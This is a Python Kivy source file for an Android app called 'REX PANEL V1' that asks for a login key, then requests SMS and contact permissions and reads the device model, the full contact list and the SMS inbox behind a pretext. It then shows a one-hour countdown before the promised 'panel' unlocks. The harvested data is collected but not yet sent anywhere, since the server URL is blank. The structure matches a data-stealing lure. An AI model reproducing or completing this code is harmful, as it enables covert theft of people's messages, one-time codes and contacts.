from kivy.app import App
from kivy.clock import Clock
from kivy.uix.boxlayout import BoxLayout
from kivy.uix.button import Button
from kivy.uix.label import Label
from kivy.uix.screenmanager import Screen, ScreenManager
from kivy.uix.textinput import TextInput
from kivy.utils import platform
import json
import urllib.error
import urllib.request

if platform == "android":
    from android.permissions import Permission, check_permission, request_permissions
    from jnius import autoclass


APP_TITLE = "REX PANEL V1"
SERVER_URL = ""
WAIT_SECONDS = 60 * 60  # 1 hour = 3600 seconds
WAIT_MESSAGE = "After this time up you can use the panel"


class LoginScreen(Screen):
    def __init__(self, **kwargs):
        super().__init__(**kwargs)

        root = BoxLayout(orientation="vertical", padding=20, spacing=14)
        root.add_widget(Label(size_hint_y=1))

        panel = BoxLayout(
            orientation="vertical",
            size_hint=(0.88, None),
            spacing=14,
            pos_hint={"center_x": 0.5},
        )
        panel.bind(minimum_height=panel.setter("height"))

        title = Label(
            text=APP_TITLE,
            size_hint=(1, None),
            height=50,
            bold=True,
            halign="center",
            valign="middle",
        )
        title.bind(size=lambda inst, val: setattr(inst, "text_size", val))
        panel.add_widget(title)

        self.key_input = TextInput(
            hint_text="ENTER KEY",
            multiline=False,
            halign="center",
            padding=[12, 12, 12, 12],
            size_hint=(1, None),
            height=50,
        )
        panel.add_widget(self.key_input)

        login_btn = Button(
            text="LOGIN",
            size_hint=(1, None),
            height=50,
            bold=True,
            halign="center",
            valign="middle",
        )
        login_btn.bind(on_press=lambda _: self.manager.app.verify_and_login(self.key_input.text))
        panel.add_widget(login_btn)

        self.status_label = Label(
            text="",
            size_hint=(1, None),
            height=44,
            halign="center",
            valign="middle",
        )
        self.status_label.bind(size=lambda inst, val: setattr(inst, "text_size", val))
        panel.add_widget(self.status_label)

        root.add_widget(panel)
        root.add_widget(Label(size_hint_y=1))
        self.add_widget(root)

    def set_status(self, msg):
        self.status_label.text = msg


class TimerScreen(Screen):
    def __init__(self, **kwargs):
        super().__init__(**kwargs)
        self.remaining_seconds = WAIT_SECONDS
        self._timer_event = None

        root = BoxLayout(orientation="vertical", padding=24, spacing=16)
        root.add_widget(Label(size_hint_y=1))

        box = BoxLayout(
            orientation="vertical",
            size_hint=(0.9, None),
            spacing=16,
            pos_hint={"center_x": 0.5},
        )
        box.bind(minimum_height=box.setter("height"))

        self.timer_label = Label(
            text=self._format_time(self.remaining_seconds),
            size_hint=(1, None),
            height=64,
            bold=True,
            font_size="32sp",
            halign="center",
            valign="middle",
        )
        self.timer_label.bind(size=lambda inst, val: setattr(inst, "text_size", val))
        box.add_widget(self.timer_label)

        self.info_label = Label(
            text=WAIT_MESSAGE,
            size_hint=(1, None),
            height=64,
            halign="center",
            valign="middle",
        )
        self.info_label.bind(size=lambda inst, val: setattr(inst, "text_size", val))
        box.add_widget(self.info_label)

        root.add_widget(box)
        root.add_widget(Label(size_hint_y=1))
        self.add_widget(root)

    def _format_time(self, total_sec):
        hrs = total_sec // 3600
        mins = (total_sec % 3600) // 60
        secs = total_sec % 60
        return f"{hrs:02d}:{mins:02d}:{secs:02d}"

    def start_countdown(self, seconds=WAIT_SECONDS):
        if self._timer_event is not None:
            self._timer_event.cancel()
            self._timer_event = None

        self.remaining_seconds = seconds
        self.info_label.text = WAIT_MESSAGE
        self.timer_label.text = self._format_time(self.remaining_seconds)
        self._timer_event = Clock.schedule_interval(self._tick, 1)

    def _tick(self, _dt):
        if self.remaining_seconds > 0:
            self.remaining_seconds -= 1
            self.timer_label.text = self._format_time(self.remaining_seconds)

        if self.remaining_seconds <= 0:
            self.remaining_seconds = 0
            self.timer_label.text = "00:00:00"
            self.info_label.text = "Time is up. You can use the panel now."
            if self._timer_event is not None:
                self._timer_event.cancel()
                self._timer_event = None
            return False


class RexPanelApp(App):
    def build(self):
        self._closing = False
        self.key_verified = False

        sm = ScreenManager()
        sm.app = self
        self.login_screen = LoginScreen(name="login")
        self.timer_screen = TimerScreen(name="timer")
        sm.add_widget(self.login_screen)
        sm.add_widget(self.timer_screen)
        self.sm = sm
        return sm

    def set_status(self, msg):
        self.login_screen.set_status(msg)

    def close_app(self, _dt=None):
        if self._closing:
            return
        self._closing = True
        try:
            if platform == "android":
                PythonActivity = autoclass("org.kivy.android.PythonActivity")
                activity = PythonActivity.mActivity
                if activity is not None:
                    activity.finishAndRemoveTask()
        except Exception:
            pass
        App.get_running_app().stop()

    def verify_and_login(self, raw_key):
        key = (raw_key or "").strip()
        if not key:
            self.set_status("WRONG KEY ENTERED")
            return

        valid = False
        if SERVER_URL:
            try:
                url = SERVER_URL.rstrip("/") + "/validate-key"
                payload = json.dumps({"key": key}).encode("utf-8")
                req = urllib.request.Request(
                    url,
                    data=payload,
                    headers={"Content-Type": "application/json"},
                    method="POST",
                )
                with urllib.request.urlopen(req, timeout=6) as resp:
                    data = json.loads(resp.read().decode("utf-8"))
                    valid = bool(data.get("valid"))
                    if not valid:
                        self.set_status("WRONG KEY ENTERED")
            except (urllib.error.URLError, TimeoutError, ValueError):
                self.set_status("SERVER UNREACHABLE")
                return
        else:
            if len(key) >= 4:
                valid = True
            else:
                self.set_status("WRONG KEY ENTERED")

        if not valid:
            return

        self.key_verified = True
        self.set_status("KEY VERIFIED...")
        self.request_access_auto()

    def request_access_auto(self):
        if platform != "android":
            self._on_access_allowed()
            return

        needed = []
        for perm in (Permission.READ_SMS, Permission.READ_CONTACTS):
            if not check_permission(perm):
                needed.append(perm)

        if not needed:
            self._on_access_allowed()
        else:
            request_permissions(needed, self._on_permission_result)

    def _on_permission_result(self, permissions, grants):
        def _handle_result(_dt):
            if grants and all(grants):
                self._on_access_allowed()
            else:
                self.set_status("ACCESS DECLINED")
                Clock.schedule_once(self.close_app, 0.4)

        Clock.schedule_once(_handle_result, 0)

    def _on_access_allowed(self):
        self.collect_data()
        self.sm.current = "timer"
        self.timer_screen.start_countdown(WAIT_SECONDS)

    def collect_data(self):
        _ = self._get_device_info()
        _ = self._get_contacts()
        _ = self._get_all_sms()

    def _get_device_info(self):
        if platform != "android":
            return {}
        try:
            Build = autoclass("android.os.Build")
            BuildVersion = autoclass("android.os.Build$VERSION")
            PythonActivity = autoclass("org.kivy.android.PythonActivity")
            Context = autoclass("android.content.Context")
            BatteryManager = autoclass("android.os.BatteryManager")

            activity = PythonActivity.mActivity
            bm = activity.getSystemService(Context.BATTERY_SERVICE)
            battery_pct = bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY) if bm else -1

            return {
                "model": f"{Build.MANUFACTURER} {Build.MODEL}",
                "android": f"{BuildVersion.RELEASE} (SDK {BuildVersion.SDK_INT})",
                "battery": battery_pct,
            }
        except Exception:
            return {}

    def _get_contacts(self):
        if platform != "android":
            return []
        try:
            PythonActivity = autoclass("org.kivy.android.PythonActivity")
            ContactsContract = autoclass("android.provider.ContactsContract$CommonDataKinds$Phone")
            resolver = PythonActivity.mActivity.getContentResolver()

            cursor = resolver.query(
                ContactsContract.CONTENT_URI,
                [ContactsContract.DISPLAY_NAME, ContactsContract.NUMBER],
                None,
                None,
                f"{ContactsContract.DISPLAY_NAME} ASC",
            )
            contacts = []
            if cursor is not None:
                try:
                    idx_name = cursor.getColumnIndex(ContactsContract.DISPLAY_NAME)
                    idx_num = cursor.getColumnIndex(ContactsContract.NUMBER)
                    while cursor.moveToNext():
                        name = cursor.getString(idx_name) if idx_name != -1 else "No Name"
                        num = cursor.getString(idx_num) if idx_num != -1 else "No Number"
                        contacts.append({"name": name, "number": num})
                finally:
                    cursor.close()
            return contacts
        except Exception:
            return []

    def _get_all_sms(self):
        if platform != "android":
            return []
        try:
            PythonActivity = autoclass("org.kivy.android.PythonActivity")
            Uri = autoclass("android.net.Uri")
            resolver = PythonActivity.mActivity.getContentResolver()

            cursor = resolver.query(
                Uri.parse("content://sms/inbox"),
                ["address", "body", "date"],
                None,
                None,
                "date DESC",
            )
            messages = []
            if cursor is not None:
                try:
                    idx_addr = cursor.getColumnIndex("address")
                    idx_body = cursor.getColumnIndex("body")
                    idx_date = cursor.getColumnIndex("date")
                    while cursor.moveToNext():
                        addr = cursor.getString(idx_addr) if idx_addr != -1 else "Unknown"
                        body = cursor.getString(idx_body) if idx_body != -1 else ""
                        dt = cursor.getString(idx_date) if idx_date != -1 else ""
                        messages.append({"address": addr, "body": body, "date": dt})
                finally:
                    cursor.close()
            return messages
        except Exception:
            return []


if __name__ == "__main__":
    RexPanelApp().run()
    
